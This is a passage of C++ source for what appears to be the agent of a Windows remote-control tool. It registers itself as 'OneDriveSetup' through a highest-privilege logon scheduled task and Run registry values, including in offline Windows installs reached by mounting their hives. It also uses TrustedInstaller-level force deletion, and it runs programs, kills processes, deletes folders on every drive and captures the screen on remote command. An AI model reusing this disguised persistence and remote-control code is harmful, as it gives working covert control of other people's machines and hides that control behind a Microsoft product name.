            // ★ 当前系统：计划任务（添加）/ 计划任务+注册表双路清理（卸载）
            if (add) {
                // ★ 先摘掉针对目标exe的“重启后删除”登记（卸载运行中的
                // 被控端时留下的），否则下次重启会把刚拷好的exe删掉、
                // 任务指向空文件（详见 ScrubPendingDeleteForFile）
                ScrubPendingDeleteForFile(wCopyTargetPath);
                // ★ 任务已存在就跳过创建（幂等）：重复点"一键添加"不再
                //   反复建任务；不存在才建，建完回查确认（2026-12-05 定）
                if (StartupTaskExists()) {
                    result += "OK|" + string(1, letter) +
                        "盘 计划任务:已存在,跳过添加|" + cpuTag + "\r\n";
                }
                else {
                    // 创建计划任务，退出码要看，建完还要回查确认任务真的在
                    int rc = RunCmdWaitExit(
                        L"cmd.exe /c schtasks /create /tn \"OneDriveSetup\" /tr \""
                        + wTargetExePath
                        + L"\" /sc onlogon /rl HIGHEST /f", 15000);
                    // ★ 回查用重试版：Win7任务服务注册有延迟，单次回查会
                    // 把成功误判成失败（见 StartupTaskExistsRetry 注释）
                    if (StartupTaskExistsRetry()) {
                        string line = "OK|" + string(1, letter) +
                            "盘 计划任务:已添加(已确认)";
                        // ★ 添加成功后立即把被控端拉起来，不必等下次登录：
                        // 部署场景下目标程序还没在运行，靠任务的 /run 触发
                        // 一次。目标就是本进程自己时跳过（已在运行，再拉
                        // 一个新实例只会去等互斥体）
                        wchar_t selfExe[MAX_PATH] = {};
                        GetModuleFileNameW(NULL, selfExe, MAX_PATH);
                        // 运行状态要在 /run 之前定格：/run 拉起的进程会立刻
                        // 出现在进程列表里，事后再查会把"刚拉起"误判成"早就在"
                        bool agentWasRunning =
                            !FindProcessByName(L"OneDriveSetup.exe").empty();
                        if (_wcsicmp(selfExe, wTargetExePath.c_str()) != 0 &&
                            !agentWasRunning) {
                            int runRc = RunCmdWaitExit(
                                L"cmd.exe /c schtasks /run /tn \"OneDriveSetup\"",
                                10000);
                            if (runRc == 0)
                                line += ",已立即运行";
                            else
                                line += ",立即运行失败(退出码=" +
                                    to_string(runRc) + ",重启后仍会自启)";
                        }
                        if (_wcsicmp(selfExe, wTargetExePath.c_str()) != 0 &&
                            agentWasRunning)
                            line += ",被控端已在运行,未重复启动";
                        result += line + "|" + cpuTag + "\r\n";
                    }
                    else {
                        result += "ERROR|" + string(1, letter) +
                            "盘 计划任务:添加失败(确认不存在,退出码=" +
                            to_string(rc) + ")|" + cpuTag + "\r\n";
                    }
                }
            }
            else {
                bool allOk = true;

                // ---- 第一路：计划任务 ----
                string taskReport;
                if (!StartupTaskExists()) {
                    taskReport = "计划任务:原本无";
                }
                else {
                    // 先禁用（确保即使删不掉，重启后也不再运行），结果不拦后续删除
                    RunCmdWaitExit(
                        L"cmd.exe /c schtasks /change /tn \"OneDriveSetup\" /disable",
                        10000);
                    Sleep(500);
                    // 方法1：schtasks 直接删
                    int rc1 = RunCmdWaitExit(
                        L"cmd.exe /c schtasks /delete /tn \"OneDriveSetup\" /f",
                        15000);
                    // 方法2：PowerShell 注销（schtasks 没删掉才走）
                    if (StartupTaskExists()) {
                        RunCmdWaitExit(
                            L"powershell.exe -WindowStyle Hidden -Command \"Unregister-ScheduledTask -TaskName 'OneDriveSetup' -Confirm:$false\"",
                            30000);
                    }
                    // 方法3：TI 权限再删一次
                    if (StartupTaskExists()) {
                        TIHelper::RunAsTI(
                            L"cmd.exe /c schtasks /delete /tn \"OneDriveSetup\" /f");
                    }
                    // 方法4：强删任务定义文件（终极兜底）
                    if (StartupTaskExists()) {
                        TIHelper::ForceDelete(
                            L"C:\\Windows\\System32\\Tasks\\OneDriveSetup");
                    }
                    // ★ 最终以回查为准回报，不再无条件报成功
                    if (!StartupTaskExists()) {
                        taskReport = "计划任务:已删除(已确认)";
                    }
                    else {
                        taskReport = "计划任务:删除失败(仍存在,schtasks退出码=" +
                            to_string(rc1) + ")";
                        allOk = false;
                    }
                }

                // ---- 第二路：注册表 Run（兼容任何版本/任何程序写下的启动项）----
                string runReport;
                if (!StartupRunValueExists()) {
                    runReport = "注册表Run:原本无";
                }
                else {
                    HKEY hRun = NULL;
                    bool delOk = false;
                    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, KEY_SET_VALUE | KEY_WOW64_64KEY, &hRun) == ERROR_SUCCESS) {
                        LONG r1 = RegDeleteValueW(hRun, L"OneDriveSetup");
                        RegCloseKey(hRun);
                        delOk = (r1 == ERROR_SUCCESS || r1 == ERROR_FILE_NOT_FOUND);
                    }
                    if (!delOk) {
                        TIHelper::RegDeleteAsTI(HKEY_LOCAL_MACHINE,
                            L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                            L"OneDriveSetup");
                    }
                    // 顺带清理 StartupApproved\Run 里的同名禁用记录（有无不影响判定）
                    HKEY hAp = NULL;
                    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run",
                        0, KEY_SET_VALUE | KEY_WOW64_64KEY, &hAp) == ERROR_SUCCESS) {
                        RegDeleteValueW(hAp, L"OneDriveSetup");
                        RegCloseKey(hAp);
                    }
                    if (!StartupRunValueExists()) {
                        runReport = "注册表Run:已删除(已确认)";
                    }
                    else {
                        runReport = "注册表Run:删除失败(仍存在)";
                        allOk = false;
                    }
                }

                // ---- 删除复制过去的exe文件（是自身时改为重启后删除）----
                {
                    wchar_t currentExe[MAX_PATH] = {};
                    GetModuleFileNameW(NULL, currentExe, MAX_PATH);
                    if (_wcsicmp(currentExe, wCopyTargetPath.c_str()) == 0) {
                        MoveFileExW(wCopyTargetPath.c_str(), NULL,
                            MOVEFILE_DELAY_UNTIL_REBOOT);
                    }
                    else {
                        TIHelper::ForceDelete(wCopyTargetPath);
                    }
                }

                result += string(allOk ? "OK|" : "ERROR|") +
                    string(1, letter) + "盘 " + taskReport + "; " + runReport +
                    "|" + cpuTag + "\r\n";
            }
        }
        else {
            // 离线系统用RegLoadKey
            string tempKeyName = "FortodeskStartup_" + string(1, letter);
            wstring wTempKey = Utf8ToWide(tempKeyName);

            // ★ 先卸载可能残留的同名key，再挂载
            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());
            Sleep(200);
            LONG loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE,
                wTempKey.c_str(), wSoftwarePath.c_str());
            if (loadRet == ERROR_SHARING_VIOLATION) {
                Sleep(800);
                loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE,
                    wTempKey.c_str(), wSoftwarePath.c_str());
            }
            if (loadRet != ERROR_SUCCESS) {
                char errMsg[256];
                sprintf_s(errMsg,
                    "ERROR|%c盘 注册表挂载失败 错误码:%ld|%s",
                    letter, loadRet, cpuTag.c_str());
                result += string(errMsg) + "\r\n";
                continue;
            }

            // ★ 清理 StartupApproved\Run 里的同名项
            wstring wApprovedKey = wTempKey +
                L"\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run";
            HKEY hApproved = NULL;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, wApprovedKey.c_str(),
                0, KEY_SET_VALUE | KEY_WOW64_64KEY, &hApproved) == ERROR_SUCCESS)
            {
                RegDeleteValueW(hApproved, valueName);
                RegCloseKey(hApproved);
            }

            wstring wFullRunKey = wTempKey + L"\\" + runSubKey;
            HKEY hRun;
            if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, wFullRunKey.c_str(),
                0, NULL, REG_OPTION_NON_VOLATILE,
                KEY_SET_VALUE | KEY_WOW64_64KEY,
                NULL, &hRun, NULL) == ERROR_SUCCESS) {
                if (add) {
                    wstring wVal = wTargetExePath;
                    LONG setRet = RegSetValueExW(hRun, valueName, 0, REG_SZ,
                        (LPBYTE)wVal.c_str(),
                        (DWORD)((wVal.size() + 1) * sizeof(wchar_t)));
                    // 写后回查确认
                    LONG qRet = RegQueryValueExW(hRun, valueName,
                        NULL, NULL, NULL, NULL);
                    if (setRet == ERROR_SUCCESS && qRet == ERROR_SUCCESS) {
                        result += "OK|" + string(1, letter) +
                            "盘 注册表Run:已添加(已确认)|" + cpuTag + "\r\n";
                    }
                    else {
                        result += "ERROR|" + string(1, letter) +
                            "盘 注册表Run:添加失败(回查不到)|" + cpuTag + "\r\n";
                    }
                }
                else {
                    bool offOk = true;

                    // 离线第一路：Run 值，先记删前有无，删后在同一句柄上回查
                    bool runHad = (RegQueryValueExW(hRun, valueName,
                        NULL, NULL, NULL, NULL) == ERROR_SUCCESS);
                    string runReport;
                    if (!runHad) {
                        runReport = "注册表Run:原本无";
                    }
                    else {
                        RegDeleteValueW(hRun, valueName);
                        bool runGone = (RegQueryValueExW(hRun, valueName,
                            NULL, NULL, NULL, NULL) == ERROR_FILE_NOT_FOUND);
                        if (runGone) {
                            runReport = "注册表Run:已删除(已确认)";
                        }
                        else {
                            runReport = "注册表Run:删除失败(仍存在)";
                            offOk = false;
                        }
                    }

                    // 离线第二路：计划任务残留——任务定义文件 + TaskCache 登记
                    // （TaskCache 就在本次挂载的 SOFTWARE 蜂巢里）
                    wstring wTaskPath = wstring(1, (wchar_t)letter) +
                        L":\\Windows\\System32\\Tasks\\OneDriveSetup";
                    bool taskFileHad =
                        (GetFileAttributesW(wTaskPath.c_str()) !=
                            INVALID_FILE_ATTRIBUTES);
                    wstring wTreeKey = wTempKey +
                        L"\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree\\OneDriveSetup";
                    HKEY hTree = NULL;
                    bool treeHad = (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                        wTreeKey.c_str(), 0, KEY_READ | KEY_WOW64_64KEY,
                        &hTree) == ERROR_SUCCESS);
                    if (hTree) RegCloseKey(hTree);

                    string taskReport;
                    if (!taskFileHad && !treeHad) {
                        taskReport = "计划任务:原本无";
                    }
                    else {
                        if (treeHad)
                            RegDeleteTreeW(HKEY_LOCAL_MACHINE, wTreeKey.c_str());
                        // TaskCache\Tasks 下按 Path 值找同名任务的 GUID 项一并删
                        wstring wTasksKey = wTempKey +
                            L"\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tasks";
                        HKEY hTasks = NULL;
                        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, wTasksKey.c_str(),
                            0, KEY_READ | KEY_SET_VALUE | KEY_WOW64_64KEY,
                            &hTasks) == ERROR_SUCCESS) {
                            wchar_t subName[256];
                            DWORD idx = 0;
                            while (true) {
                                DWORD subLen = 256;
                                LONG eRet = RegEnumKeyExW(hTasks, idx,
                                    subName, &subLen, NULL, NULL, NULL, NULL);
                                if (eRet != ERROR_SUCCESS) break;
                                HKEY hOne = NULL;
                                wstring wOneKey = wTasksKey + L"\\" + subName;
                                if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                                    wOneKey.c_str(), 0,
                                    KEY_QUERY_VALUE | KEY_WOW64_64KEY,
                                    &hOne) == ERROR_SUCCESS) {
                                    wchar_t pathVal[512] = {};
                                    DWORD pathSize = sizeof(pathVal);
                                    DWORD pathType = 0;
                                    LONG vRet = RegQueryValueExW(hOne, L"Path",
                                        NULL, &pathType, (LPBYTE)pathVal,
                                        &pathSize);
                                    RegCloseKey(hOne);
                                    if (vRet == ERROR_SUCCESS &&
                                        _wcsicmp(pathVal, L"\\OneDriveSetup") == 0) {
                                        RegDeleteTreeW(HKEY_LOCAL_MACHINE,
                                            wOneKey.c_str());
                                        continue;  // 删后索引不变，继续枚举当前位置
                                    }
                                }
                                idx++;
                            }
                            RegCloseKey(hTasks);
                        }
                        if (taskFileHad)
                            TIHelper::ForceDelete(wTaskPath);
                        // 回查确认：文件不在、Tree 项不在，才算删干净
                        bool fileGone =
                            (GetFileAttributesW(wTaskPath.c_str()) ==
                                INVALID_FILE_ATTRIBUTES);
                        HKEY hTree2 = NULL;
                        bool treeGone = (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                            wTreeKey.c_str(), 0, KEY_READ | KEY_WOW64_64KEY,
                            &hTree2) != ERROR_SUCCESS);
                        if (hTree2) RegCloseKey(hTree2);
                        if (fileGone && treeGone) {
                            taskReport = "计划任务:已删除(已确认)";
                        }
                        else {
                            taskReport = "计划任务:删除失败(仍有残留)";
                            offOk = false;
                        }
                    }

                    result += string(offOk ? "OK|" : "ERROR|") +
                        string(1, letter) + "盘 " + taskReport + "; " + runReport +
                        "|" + cpuTag + "\r\n";
                }
                RegCloseKey(hRun);
            }
            else {
                char errMsg[128];
                sprintf_s(errMsg, "ERROR|%c盘 打开Run键失败|%s",
                    letter, cpuTag.c_str());
                result += string(errMsg) + "\r\n";
            }

            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());
        }
    }

    if (!foundAny)
        result = "ERROR|未找到任何Windows系统分区|" + cpuTag;

    // ★ 恢复WOW64文件系统重定向
    Wow64RevertWow64FsRedirection(oldFsRedirection);

    return result;
}

// ===== 运行程序 =====
string RunProgram(const string& cmdLineUtf8)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    if (cmdLineUtf8.empty())
        return "ERROR|参数为空|" + cpuTag;

    // 分离可执行文件路径和参数
    // 支持两种格式：
    //   带引号：  "C:\Program Files\app.exe" /S
    //   不带引号：C:\app.exe /S
    wstring wCmdLine = Utf8ToWide(cmdLineUtf8);

    wstring wExePath, wArgs;
    if (!wCmdLine.empty() && wCmdLine[0] == L'"') {
        // 带引号，找结束引号
        size_t endQuote = wCmdLine.find(L'"', 1);
        if (endQuote != wstring::npos) {
            wExePath = wCmdLine.substr(1, endQuote - 1);
            wArgs = (endQuote + 1 < wCmdLine.size())
                ? wCmdLine.substr(endQuote + 1) : L"";
            // 去掉args前导空格
            while (!wArgs.empty() && wArgs[0] == L' ') wArgs = wArgs.substr(1);
        }
        else {
            wExePath = wCmdLine;
        }
    }
    else {
        // ★ 不带引号：先检查整个字符串是否是完整路径（处理路径含空格的情况）
        if (GetFileAttributesW(wCmdLine.c_str()) != INVALID_FILE_ATTRIBUTES) {
            // 整个字符串就是完整路径，不含参数
            wExePath = wCmdLine;
        }
        else {
            // 从后往前找空格，逐步尝试哪段是有效路径
            wstring candidate = wCmdLine;
            wstring argsCandidate;
            bool found = false;
            size_t spacePos = wCmdLine.rfind(L' ');
            while (spacePos != wstring::npos) {
                candidate = wCmdLine.substr(0, spacePos);
                argsCandidate = wCmdLine.substr(spacePos + 1);
                if (GetFileAttributesW(candidate.c_str()) != INVALID_FILE_ATTRIBUTES) {
                    found = true;
                    break;
                }
                if (spacePos == 0) break;
                spacePos = wCmdLine.rfind(L' ', spacePos - 1);
            }
            if (found) {
                wExePath = candidate;
                wArgs = argsCandidate;
                while (!wArgs.empty() && wArgs[0] == L' ') wArgs = wArgs.substr(1);
            }
            else {
                // 找不到有效路径，按第一个空格分割（原来的逻辑）
                spacePos = wCmdLine.find(L' ');
                if (spacePos != wstring::npos) {
                    wExePath = wCmdLine.substr(0, spacePos);
                    wArgs = wCmdLine.substr(spacePos + 1);
                    while (!wArgs.empty() && wArgs[0] == L' ') wArgs = wArgs.substr(1);
                }
                else {
                    wExePath = wCmdLine;
                }
            }
        }
    }

    // 组装完整命令行
    wstring wFullCmd;
    if (wArgs.empty())
        wFullCmd = L"\"" + wExePath + L"\"";
    else
        wFullCmd = L"\"" + wExePath + L"\" " + wArgs;

    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_SHOWNORMAL;
    PROCESS_INFORMATION pi = {};

    // ★ 先尝试 CreateProcess（exe直接启动），失败则用 ShellExecute（关联程序打开）
    BOOL launched = CreateProcessW(
        wExePath.c_str(),
        &wFullCmd[0],
        NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    if (launched) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    else {
        // ★ exe启动失败或非exe文件，用ShellExecuteW用关联程序打开
        // 参数不为空时用 ShellExecute 也能带参数
        HINSTANCE hInst = ShellExecuteW(
            NULL, L"open",
            wExePath.c_str(),
            wArgs.empty() ? NULL : wArgs.c_str(),
            NULL, SW_SHOWNORMAL);

        // ShellExecuteW 返回值大于32表示成功
        if ((INT_PTR)hInst <= 32) {
            DWORD err = GetLastError();
            char errMsg[256];
            sprintf_s(errMsg, "ERROR|启动失败 错误码:%lu|%s", err, cpuTag.c_str());
            return string(errMsg);
        }
    }

    // ★ string拼接（B18）：完整路径拼进okMsg[512]，超长即终止进程
    return "OK|已启动: " + WideToUtf8(wExePath) + "|" + cpuTag;
}

// ===== 结束进程（支持通配符）=====
// 通配符匹配：* 匹配任意字符，? 匹配单个字符
bool WildcardMatch(const wstring& pattern, const wstring& str)
{
    // 转小写比较
    wstring p = pattern, s = str;
    transform(p.begin(), p.end(), p.begin(), ::tolower);
    transform(s.begin(), s.end(), s.begin(), ::tolower);

    size_t pi = 0, si = 0;
    size_t starPos = wstring::npos, matchPos = 0;

    while (si < s.size()) {
        if (pi < p.size() && (p[pi] == L'?' || p[pi] == s[si])) {
            pi++; si++;
        }
        else if (pi < p.size() && p[pi] == L'*') {
            starPos = pi++;
            matchPos = si;
        }
        else if (starPos != wstring::npos) {
            pi = starPos + 1;
            si = ++matchPos;
        }
        else {
            return false;
        }
    }
    while (pi < p.size() && p[pi] == L'*') pi++;
    return pi == p.size();
}

string KillProcessByPattern(const string& patternListUtf8)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    if (patternListUtf8.empty())
        return "ERROR|参数为空|" + cpuTag;

    // 解析逗号分隔的进程名列表
    vector<wstring> patterns;
    {
        string tmp = patternListUtf8;
        size_t pos = 0;
        while ((pos = tmp.find(',')) != string::npos) {
            string part = tmp.substr(0, pos);
            // 去空格
            while (!part.empty() && part.front() == ' ') part = part.substr(1);
            while (!part.empty() && part.back() == ' ') part.pop_back();
            if (!part.empty()) patterns.push_back(Utf8ToWide(part));
            tmp = tmp.substr(pos + 1);
        }
        while (!tmp.empty() && tmp.front() == ' ') tmp = tmp.substr(1);
        while (!tmp.empty() && tmp.back() == ' ') tmp.pop_back();
        if (!tmp.empty()) patterns.push_back(Utf8ToWide(tmp));
    }

    if (patterns.empty())
        return "ERROR|未解析到任何进程名|" + cpuTag;

    string result;

    // 枚举所有进程
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return "ERROR|无法枚举进程|" + cpuTag;

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);

    // 收集匹配的进程
    struct MatchedProc { DWORD pid; wstring name; };
    vector<MatchedProc> matched;

    if (Process32FirstW(hSnap, &pe)) {
        do {
            wstring procName(pe.szExeFile);
            for (auto& pat : patterns) {
                if (WildcardMatch(pat, procName)) {
                    matched.push_back({ pe.th32ProcessID, procName });
                    break;
                }
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);

    if (matched.empty()) {
        result = "INFO|未找到匹配的进程|" + cpuTag;
        return result;
    }

    // 逐个结束
    for (auto& m : matched) {
        HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, m.pid);
        if (!hProc) {
            DWORD err = GetLastError();
            char errMsg[256];
            sprintf_s(errMsg, "FAIL|%s (PID:%lu) 结束失败 错误码:%lu|%s",
                WideToUtf8(m.name).c_str(), m.pid, err, cpuTag.c_str());
            result += string(errMsg) + "\n";
            continue;
        }
        if (!TerminateProcess(hProc, 0)) {
            DWORD err = GetLastError();
            char errMsg[256];
            sprintf_s(errMsg, "FAIL|%s (PID:%lu) 结束失败 错误码:%lu|%s",
                WideToUtf8(m.name).c_str(), m.pid, err, cpuTag.c_str());
            result += string(errMsg) + "\n";
        }
        else {
            char okMsg[256];
            sprintf_s(okMsg, "OK|%s (PID:%lu) 已结束|%s",
                WideToUtf8(m.name).c_str(), m.pid, cpuTag.c_str());
            result += string(okMsg) + "\n";
        }
        CloseHandle(hProc);
    }

    return result;
}

string DeletePath(const string& pathUtf8)
{
    wstring path = Utf8ToWide(pathUtf8);
    DWORD attr = GetFileAttributesW(path.c_str());

    if (attr == INVALID_FILE_ATTRIBUTES)
        return u8"ERROR:路径不存在:" + pathUtf8;

    bool ok = false;

    // 第一步：普通方式
    if (attr & FILE_ATTRIBUTE_DIRECTORY)
        ok = DeleteDirectory(path);
    else {
        SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_NORMAL);
        ok = DeleteFileW(path.c_str());
    }

    if (ok) return u8"OK:删除成功:" + pathUtf8;

    // 第二步：失败了用TIHelper兜底（B24：本地TI_ForceDeleteFile/Dir
    // 已删除，统一走 TIHelper::ForceDelete——夺所有权+递归ACL+TI
    // 删除+回查确认，比原本地实现更完整）
    ok = TIHelper::ForceDelete(path);

    if (ok)
        return u8"OK:删除成功(TI):" + pathUtf8;
    else
        return u8"ERROR:删除失败:" + pathUtf8;
}

// 遍历所有非只读盘符，删除根目录下指定名称的目录
string DeleteDirOnAllDrives(SOCKET reportSocket, const string& dirNameUtf8)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    auto Report = [&](const string& msg) {
        if (reportSocket != INVALID_SOCKET)
            SendPacketSafe(reportSocket, CMD_DEL_DIR_RES,
                vector<char>(msg.begin(), msg.end()));
    };

    if (dirNameUtf8.empty()) {
        Report("ERROR|目录名不能为空|" + cpuTag);
        return "ERROR";
    }

    wstring wDirName = Utf8ToWide(dirNameUtf8);
    int foundCount = 0, deletedCount = 0;

    DWORD drives = GetLogicalDrives();
    // 从 Z 往 A 遍历
    for (int i = 25; i >= 0; i--) {
        if (!(drives & (1 << i))) continue;

        char letter = 'A' + i;
        string rootA = string(1, letter) + ":\\";

        // 跳过只读盘（CD-ROM 等）
        UINT driveType = GetDriveTypeA(rootA.c_str());
        if (driveType == DRIVE_CDROM || driveType == DRIVE_UNKNOWN ||
            driveType == DRIVE_NO_ROOT_DIR)
            continue;

        // 检查目录是否存在
        wstring targetPath = Utf8ToWide(rootA) + wDirName;
        DWORD attr = GetFileAttributesW(targetPath.c_str());
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        if (!(attr & FILE_ATTRIBUTE_DIRECTORY)) continue;

        foundCount++;
        string foundMsg = "FOUND|" + rootA + dirNameUtf8 + "|" + cpuTag;
        Report(foundMsg);

        // 删除目录
        string delResult = DeletePath(WideToUtf8(targetPath));
        if (delResult.find("OK:") == 0) {
            deletedCount++;
            Report("OK|已删除: " + rootA + dirNameUtf8 + "|" + cpuTag);
        }
        else {
            Report("ERROR|删除失败: " + rootA + dirNameUtf8 +
                " 原因:" + delResult + "|" + cpuTag);
        }
    }

    char finalMsg[512];
    if (foundCount == 0) {
        sprintf_s(finalMsg, "DONE|所有盘符均未找到目录 [%s]|%s",
            dirNameUtf8.c_str(), cpuTag.c_str());
    }
    else {
        sprintf_s(finalMsg, "DONE|共找到 %d 处，成功删除 %d 处|%s",
            foundCount, deletedCount, cpuTag.c_str());
    }
    Report(string(finalMsg));
    return string(finalMsg);
}


// 获取所有逻辑磁盘，返回格式：每行一个盘符 "C:\|磁盘类型|卷标\n"
string ListDrives()
{
    string result;
    DWORD drives = GetLogicalDrives();
    for (char c = 'A'; c <= 'Z'; c++) {
        if (!(drives & (1 << (c - 'A')))) continue;
        string root = string(1, c) + ":\\";
        UINT type = GetDriveTypeA(root.c_str());
        string typeStr;
        switch (type) {
        case DRIVE_FIXED:    typeStr = "本地磁盘"; break;
        case DRIVE_REMOVABLE:typeStr = "可移动磁盘"; break;
        case DRIVE_REMOTE:   typeStr = "网络磁盘"; break;
        case DRIVE_CDROM:    typeStr = "光驱"; break;
        case DRIVE_RAMDISK:  typeStr = "RAM磁盘"; break;
        default:             typeStr = "未知"; break;
        }
        // 获取卷标
        wchar_t volName[256] = {};
        wstring wroot = Utf8ToWide(root);
        GetVolumeInformationW(wroot.c_str(), volName, 256, NULL, NULL, NULL, NULL, 0);
        string label = WideToUtf8(wstring(volName));
        result += root + "|" + typeStr + "|" + label + "\n";
    }
    return result;
}

// ===== 获取目录列表 =====
string ListDirectory(const string& dirPathUtf8)
{
    wstring dirPath = Utf8ToWide(dirPathUtf8);

    // ★ 空路径判空（B20）：back()对空wstring是未定义行为，可崩
    if (dirPath.empty())
        return "ERROR:路径为空";

    wstring searchPath = dirPath;
    if (searchPath.back() != L'\\')
        searchPath += L"\\";

    searchPath += L"*";

    string result;

    WIN32_FIND_DATAW ffd;
    HANDLE hFind = FindFirstFileW(searchPath.c_str(), &ffd);

    if (hFind == INVALID_HANDLE_VALUE)
        return "ERROR:无法打开目录:" + dirPathUtf8;

    do
    {
        wstring name = ffd.cFileName;

        if (name == L"." || name == L"..")
            continue;

        bool isDir = (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;

        ULARGE_INTEGER fileSize;
        fileSize.HighPart = ffd.nFileSizeHigh;
        fileSize.LowPart = ffd.nFileSizeLow;

        SYSTEMTIME st;
        FileTimeToSystemTime(&ffd.ftLastWriteTime, &st);

        char timeBuf[32];
        sprintf_s(timeBuf, "%04d-%02d-%02d %02d:%02d",
            st.wYear, st.wMonth, st.wDay,
            st.wHour, st.wMinute);

        string nameUtf8 = WideToUtf8(name);

        char line[1024];

        if (isDir)
            sprintf_s(line, "D|%s|0|%s\n", nameUtf8.c_str(), timeBuf);
        else
            sprintf_s(line, "F|%s|%llu|%s\n", nameUtf8.c_str(), fileSize.QuadPart, timeBuf);

        result += line;

    } while (FindNextFileW(hFind, &ffd));

    FindClose(hFind);

    return result;
}

// ===== 截图相关 =====

vector<DWORD> FindProcessByName(const wstring& name)
{
    vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name.c_str()) == 0)
                pids.push_back(pe.th32ProcessID);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pids;
}

HWND FindProcessWindow(DWORD pid)
{
    struct EnumData { DWORD pid; HWND hwnd; };
    EnumData data = { pid, NULL };
    EnumWindows([](HWND hwnd, LPARAM lParam) -> BOOL {
        EnumData* p = (EnumData*)lParam;
        DWORD winpid = 0;
        GetWindowThreadProcessId(hwnd, &winpid);
        if (winpid == p->pid && IsWindowVisible(hwnd)) {
            p->hwnd = hwnd;
            return FALSE;
        }
        return TRUE;
        }, (LPARAM)&data);
    return data.hwnd;
}

// 获取当前时间戳字符串，格式：20260302200705
// 在 GetTimestamp() 函数里，确保缓冲区清零
string GetTimestamp() {
    SYSTEMTIME st;
    GetLocalTime(&st);
    char buf[32] = { 0 }; // ← 关键：初始化为0，防止垃圾数据
    sprintf_s(buf, "%04d%02d%02d%02d%02d%02d",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return string(buf); // string 会自动找 \0，但如果 buf 里有乱码 \0 就糟了
}

// 获取GDI+编码器CLSID
int GetEncoderClsid(const WCHAR* format, CLSID* pClsid)
{
    UINT num = 0, size = 0;
    GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;

    ImageCodecInfo* pInfo = (ImageCodecInfo*)malloc(size);
    if (!pInfo) return -1;
    GetImageEncoders(num, size, pInfo);

    for (UINT i = 0; i < num; i++) {
        if (wcscmp(pInfo[i].MimeType, format) == 0) {
            *pClsid = pInfo[i].Clsid;
            free(pInfo);
            return i;
        }
    }
    free(pInfo);
    return -1;
}

// 截图并保存为JPG
bool CaptureHwndToFile(HWND hwnd, const wstring& savePath)
{
    int x = 0, y = 0, width, height;
    if (hwnd == NULL) {
        // 全屏，用物理分辨率防止DPI缩放导致截图不全
        GetPhysicalScreenSize(width, height);
    }
    else {
        RECT rect;
        GetWindowRect(hwnd, &rect);
        x = rect.left;
        y = rect.top;
        width = rect.right - rect.left;
        height = rect.bottom - rect.top;
        if (width <= 0 || height <= 0) return false;
    }

    HDC hScreen = GetDC(NULL);
    HDC hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreen, width, height);
    // ★ 保存旧位图（B8）：删除前必须先选回，否则DeleteObject因位图仍被
    // 选入DC而失败，每次截图泄漏一张全屏位图
    HBITMAP hOldBitmap = (HBITMAP)SelectObject(hMem, hBitmap);

    // ★ 优先用PrintWindow抓窗口真实内容（绕过DWM层级问题）
    // PW_RENDERFULLCONTENT=2，能抓到DWM合成层的完整内容，不受遮挡影响
    BOOL pwOk = FALSE;
    if (hwnd != NULL) {
        // ★ 先尝试 flag=2（Win8.1+专用）
        pwOk = PrintWindow(hwnd, hMem, 2);

        // ★ 验证是否全黑
        if (pwOk) {
            bool allBlack = true;
            for (int sx : {width / 4, width / 2, width * 3 / 4}) {
                for (int sy : {height / 4, height / 2, height * 3 / 4}) {
                    if (GetPixel(hMem, sx, sy) != RGB(0, 0, 0)) {
                        allBlack = false;
                        break;
                    }
                }
                if (!allBlack) break;
            }
            if (allBlack) pwOk = FALSE;
        }

        // ★ flag=2全黑，降级到flag=0再试
        if (!pwOk) {
            pwOk = PrintWindow(hwnd, hMem, 0);

            // ★ flag=0也验证是否全黑
            if (pwOk) {
                bool allBlack = true;
                for (int sx : {width / 4, width / 2, width * 3 / 4}) {
